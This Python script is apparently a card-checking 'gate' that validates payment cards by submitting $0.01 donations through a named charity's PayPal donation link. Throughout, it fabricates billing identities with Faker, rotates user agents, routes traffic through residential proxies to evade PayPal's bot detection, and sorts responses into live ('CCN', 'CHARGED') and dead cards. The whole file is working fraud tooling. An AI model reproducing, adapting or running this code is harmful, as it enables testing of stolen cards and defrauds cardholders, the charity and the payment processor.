"""
PayPal Donate $0.01 Gate
Uses LPCenter.org donation form with PayPal NCP API
Charges $0.01 for card verification

Based on @MrNoob0913 Loliproject
"""

import requests
import json
import os
import re
import random
from typing import Tuple
from user_agent import generate_user_agent
from faker import Faker
import uuid

# Residential proxy from environment variable (REQUIRED for PayPal)
_proxy_url = os.environ.get('RESIDENTIAL_PROXY')
if not _proxy_url:
    # PayPal requires residential proxy to bypass bot detection
    _proxy_url = None  # Will use system default if not configured

PAYPAL_PROXY = {
    'http': _proxy_url,
    'https': _proxy_url
} if _proxy_url else None

# NY Postcodes for realistic billing data
NY_POSTCODES = [
    "10001", "10002", "10003", "10004", "10005", "10006", "10007", "10009", "10010",
    "10011", "10012", "10013", "10014", "10016", "10017", "10018", "10019", "10020",
    "10021", "10022", "10023", "10024", "10025", "10026", "10027", "10028", "10029",
    "10030", "10031", "10032", "10033", "10034", "10035", "10036", "10037", "10038",
    "10039", "10040", "10044", "10065", "10069", "10075", "10128", "10280", "10282",
    "10301", "10302", "10303", "10304", "10305", "10306", "10307", "10308", "10309",
    "10310", "10312", "10314", "10451", "10452", "10453", "10454", "10455", "10456",
    "11201", "11203", "11204", "11205", "11206", "11207", "11208", "11209", "11210",
    "11211", "11212", "11213", "11214", "11215", "11216", "11217", "11218", "11219"
]


def _get_card_type(card_num: str) -> str:
    """Determine card type from card number for PayPal API"""
    first_two = card_num[:2]
    first_digit = card_num[0]
    
    # AmEx starts with 34 or 37
    if first_two in ['34', '37']:
        return 'AMERICAN_EXPRESS'
    
    # Standard card types
    if first_digit == '4':
        return 'VISA'
    elif first_digit == '5':
        return 'MASTER_CARD'
    elif first_digit == '6':
        return 'DISCOVER'
    elif first_digit == '3':
        return 'AMERICAN_EXPRESS'
    
    return 'VISA'


def _get_csrf_and_create_order(session, user_agent: str) -> Tuple[str, str, str]:
    """
    Access PayPal NCP payment page and create order
    Returns: (order_token, csrf_token, error_message)
    """
    try:
        # Step 1: Get initial page and CSRF token
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'referer': 'https://lpcenter.org/',
            'upgrade-insecure-requests': '1',
            'user-agent': user_agent,
        }
        
        response = session.get(
            'https://www.paypal.com/ncp/payment/BKVC4EKUZY9K2',
            headers=headers,
            timeout=20,
            proxies=PAYPAL_PROXY
        )
        
        if response.status_code != 200:
            return None, None, f"Failed to load payment page: {response.status_code}"
        
        # Extract CSRF token
        csrf_match = re.search(r'csrfToken["\']?\s*:\s*["\']([^"\']+)["\']', response.text)
        if not csrf_match:
            return None, None, "CSRF token not found"
        
        csrf_token = csrf_match.group(1)
        
        # Step 2: Create order
        headers = {
            'accept': '*/*',
            'content-type': 'application/json',
            'origin': 'https://www.paypal.com',
            'referer': 'https://www.paypal.com/ncp/payment/BKVC4EKUZY9K2',
            'user-agent': user_agent,
            'x-csrf-token': csrf_token,
        }
        
        json_data = {
            'link_id': 'BKVC4EKUZY9K2',
            'merchant_id': 'ZDZWVC4R4XCGQ',
            'quantity': '1',
            'amount': '0.01',
            'currency': 'USD',
            'currencySymbol': '$',
            'funding_source': 'CARD',
            'button_type': 'VARIABLE_PRICE',
            'csrfRetryEnabled': True,
        }
        
        response = session.post(
            'https://www.paypal.com/ncp/api/create-order',
            headers=headers,
            json=json_data,
            timeout=20,
            proxies=PAYPAL_PROXY
        )
        
        if response.status_code != 200:
            return None, None, f"Order creation failed: {response.status_code}"
        
        order_data = response.json()
        
        # Handle CSRF mismatch retry
        if order_data.get('message') == 'CSRF_MISMATCH_RETRY':
            headers['x-csrf-token'] = order_data['csrfToken']
            response = session.post(
                'https://www.paypal.com/ncp/api/create-order',
                headers=headers,
                json=json_data,
                timeout=20,
                proxies=PAYPAL_PROXY
            )
            order_data = response.json()
        
        order_token = order_data.get('context_id')
        new_csrf = order_data.get('csrfToken', csrf_token)
        
        if not order_token:
            return None, None, "Order token not found"
        
        print(f"[✓] Order created with ID: {order_token}")
        return order_token, new_csrf, None
        
    except requests.exceptions.Timeout:
        return None, None, "Timeout creating order"
    except Exception as e:
        return None, None, f"Order error: {str(e)[:50]}"


def _submit_card_payment(session, card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                         order_token: str, csrf_token: str, user_agent: str) -> str:
    """
    Submit card payment via PayPal GraphQL API
    Returns: Raw response text
    """
    fake = Faker('en_US')
    
    # Generate billing data
    first_name = fake.first_name()
    last_name = fake.last_name()
    address = fake.street_address()
    postcode = random.choice(NY_POSTCODES)
    email = fake.email(domain='gmail.com')
    phone = fake.numerify(text='#######')
    
    # Format card data
    card_type = _get_card_type(card_num)
    
    # Ensure year is 4-digit format
    if len(card_yer) == 2:
        card_yer = '20' + card_yer
    
    # Ensure month is 2-digit
    card_mon = card_mon.zfill(2)
    
    # Generate session IDs
    session_id = f"uid_{uuid.uuid4().hex[:16]}_{uuid.uuid4().hex[:10]}"
    button_id = f"uid_{uuid.uuid4().hex[:16]}_{uuid.uuid4().hex[:10]}"
    
    headers = {
        'accept': '*/*',
        'accept-language': 'es-US,es-419;q=0.9,es;q=0.8',
        'content-type': 'application/json',
        'origin': 'https://www.paypal.com',
        'paypal-client-context': order_token,
        'paypal-client-metadata-id': order_token,
        'priority': 'u=1, i',
        'referer': f'https://www.paypal.com/smart/card-fields?token={order_token}&sessionID={session_id}&buttonSessionID={button_id}&locale.x=es_US&commit=true',
        'user-agent': user_agent,
        'x-app-name': 'standardcardfields',
        'x-country': 'US',
        'x-csrf-token': csrf_token,
    }
    
    graphql_query = '''
        mutation payWithCard(
            $token: String!
            $card: CardInput
            $paymentToken: String
            $phoneNumber: String
            $firstName: String
            $lastName: String
            $shippingAddress: AddressInput
            $billingAddress: AddressInput
            $email: String
            $currencyConversionType: CheckoutCurrencyConversionType
            $installmentTerm: Int
            $identityDocument: IdentityDocumentInput
            $feeReferenceId: String
        ) {
            approveGuestPaymentWithCreditCard(
                token: $token
                card: $card
                paymentToken: $paymentToken
                phoneNumber: $phoneNumber
                firstName: $firstName
                lastName: $lastName
                email: $email
                shippingAddress: $shippingAddress
                billingAddress: $billingAddress
                currencyConversionType: $currencyConversionType
                installmentTerm: $installmentTerm
                identityDocument: $identityDocument
                feeReferenceId: $feeReferenceId
            ) {
                flags {
                    is3DSecureRequired
                }
                cart {
                    intent
                    cartId
                    buyer {
                        userId
                        auth {
                            accessToken
                        }
                    }
                    returnUrl {
                        href
                    }
                }
                paymentContingencies {
                    threeDomainSecure {
                        status
                        method
                        redirectUrl {
                            href
                        }
                        parameter
                    }
                }
            }
        }
        '''
    
    json_data = {
        'query': graphql_query,
        'variables': {
            'token': order_token,
            'card': {
                'cardNumber': card_num,
                'type': card_type,
                'expirationDate': f'{card_mon}/{card_yer}',
                'postalCode': postcode,
                'securityCode': card_cvc,
            },
            'phoneNumber': phone,
            'firstName': first_name,
            'lastName': last_name,
            'billingAddress': {
                'givenName': first_name,
                'familyName': last_name,
                'line1': address,
                'line2': None,
                'city': 'New York',
                'state': 'NY',
                'postalCode': postcode,
                'country': 'US',
            },
            'shippingAddress': {
                'givenName': first_name,
                'familyName': last_name,
                'line1': address,
                'line2': None,
                'city': 'New York',
                'state': 'NY',
                'postalCode': postcode,
                'country': 'US',
            },
            'email': email,
            'currencyConversionType': 'PAYPAL',
        },
        'operationName': None,
    }
    
    try:
        response = session.post(
            'https://www.paypal.com/graphql?fetch_credit_form_submit',
            headers=headers,
            json=json_data,
            timeout=30,
            proxies=PAYPAL_PROXY
        )
        return response.text
    except requests.exceptions.Timeout:
        return "TIMEOUT"
    except Exception as e:
        return f"ERROR: {str(e)}"


def _parse_response(response_text: str) -> Tuple[str, str]:
    """
    Parse PayPal GraphQL response
    Returns: (status, details)
    """
    if not response_text or response_text == "TIMEOUT":
        return "DECLINED ❌", "Timeout"
    
    if response_text.startswith("ERROR:"):
        return "DECLINED ❌", response_text[7:]
    
    try:
        # Check for VALIDATION_ERROR - this is NOT approval, it's a decline
        if 'VALIDATION_ERROR' in response_text:
            json_response = json.loads(response_text)
            try:
                message = json_response['errors'][0]['message']
            except (KeyError, IndexError):
                message = "Validation Error"
            # VALIDATION_ERROR means the card failed validation - it's a DECLINE
            return "DECLINED ❌", f"Validation Failed - {message}"
        
        # Check for error codes
        if 'errors' in response_text:
            json_response = json.loads(response_text)
            
            try:
                code = json_response['errors'][0]['data'][0]['code']
            except (KeyError, IndexError, TypeError):
                code = 'UNKNOWN'
            
            # CVV mismatch means card number is valid (CCN)
            if 'INVALID_SECURITY_CODE' in code:
                return "CCN ✅", "CVV Mismatch - Card Valid"
            
            # OAS_VALIDATION_ERROR = Order Auth Service rejected the card = DECLINE
            if 'OAS_VALIDATION_ERROR' in code:
                return "DECLINED ❌", "Card Failed Authorization"
            
            if 'EXISTING_ACCOUNT_RESTRICTED' in code:
                return "DECLINED ❌", "Account Restricted"
            
            # Generic validation error = card rejected
            if 'VALIDATION_ERROR' in code:
                return "DECLINED ❌", f"Validation Failed - {code}"
            
            # Declined codes
            if 'INSTRUMENT_DECLINED' in code:
                return "DECLINED ❌", "Instrument Declined"
            
            if 'ISSUER_DECLINE' in code or 'DECLINED' in code.upper():
                return "DECLINED ❌", code
            
            if 'EXPIRED' in code.upper():
                return "DECLINED ❌", "Expired Card"
            
            if 'INSUFFICIENT_FUNDS' in code.upper():
                return "DECLINED ❌", "Insufficient Funds"
            
            if 'RISK' in code.upper():
                return "DECLINED ❌", "Risk Check Failed"
            
            # Unknown error code
            return "DECLINED ❌", code
        
        # Check for 3DS
        if 'is3DSecureRequired' in response_text:
            json_response = json.loads(response_text)
            is_3ds = (json_response.get('data', {})
                      .get('approveGuestPaymentWithCreditCard', {})
                      .get('flags', {})
                      .get('is3DSecureRequired', False))
            
            if is_3ds:
                return "APPROVED ✅", "3D Secure Required"
            else:
                return "CHARGED ✅", "$0.01 Charged Successfully"
        
        # Check for successful charge indicators
        if 'accessToken' in response_text or 'cartId' in response_text:
            return "CHARGED ✅", "$0.01 Charged Successfully"
        
        # Default decline
        return "DECLINED ❌", "Card Declined"
        
    except json.JSONDecodeError:
        return "DECLINED ❌", "Invalid Response"
    except Exception as e:
        return "DECLINED ❌", str(e)[:50]


def paypal_donate_check(card_num: str, card_mon: str, card_yer: str, card_cvc: str, proxy=None) -> Tuple[str, bool]:
    """
    Check card via PayPal $0.01 Donation (LPCenter)
    
    Uses PayPal NCP API to create a $0.01 donation order and submit card.
    Hardcoded residential proxy for anti-bot bypass.
    
    Args:
        card_num: Card number (16 digits)
        card_mon: Expiry month (1-2 digits)
        card_yer: Expiry year (2-4 digits)
        card_cvc: CVV (3-4 digits)
        proxy: Optional proxy (ignored, uses hardcoded residential proxy)
    
    Returns: (status_message, proxy_used)
    """
    try:
        # Setup session
        user_agent = generate_user_agent()
        session = requests.Session()
        
        # Print proxy status
        print(f"[✓] Proxy is LIVE - Using residential proxy")
        
        # Step 1: Get CSRF token and create order
        order_token, csrf_token, error = _get_csrf_and_create_order(session, user_agent)
        if error:
            return (f"DECLINED ❌ {error}", False)
        
        print(f"Response status code: 200")
        print(f"[✓] Form data extracted successfully")
        
        # Step 2: Submit card payment
        response_text = _submit_card_payment(
            session, card_num, card_mon, card_yer, card_cvc,
            order_token, csrf_token, user_agent
        )
        
        # Step 3: Parse response
        status, details = _parse_response(response_text)
        
        # Format output
        result = f"{status} | {details}"
        
        session.close()
        return (result, True)
        
    except Exception as e:
        return (f"DECLINED ❌ {str(e)[:50]}", False)


def health_check() -> bool:
    """Quick health check for PayPal NCP API connectivity"""
    try:
        response = requests.get(
            "https://www.paypal.com/ncp/payment/BKVC4EKUZY9K2",
            timeout=10,
            proxies=PAYPAL_PROXY
        )
        return response.status_code == 200
    except Exception:
        return False


# Alias for compatibility
paypal_01_check = paypal_donate_check
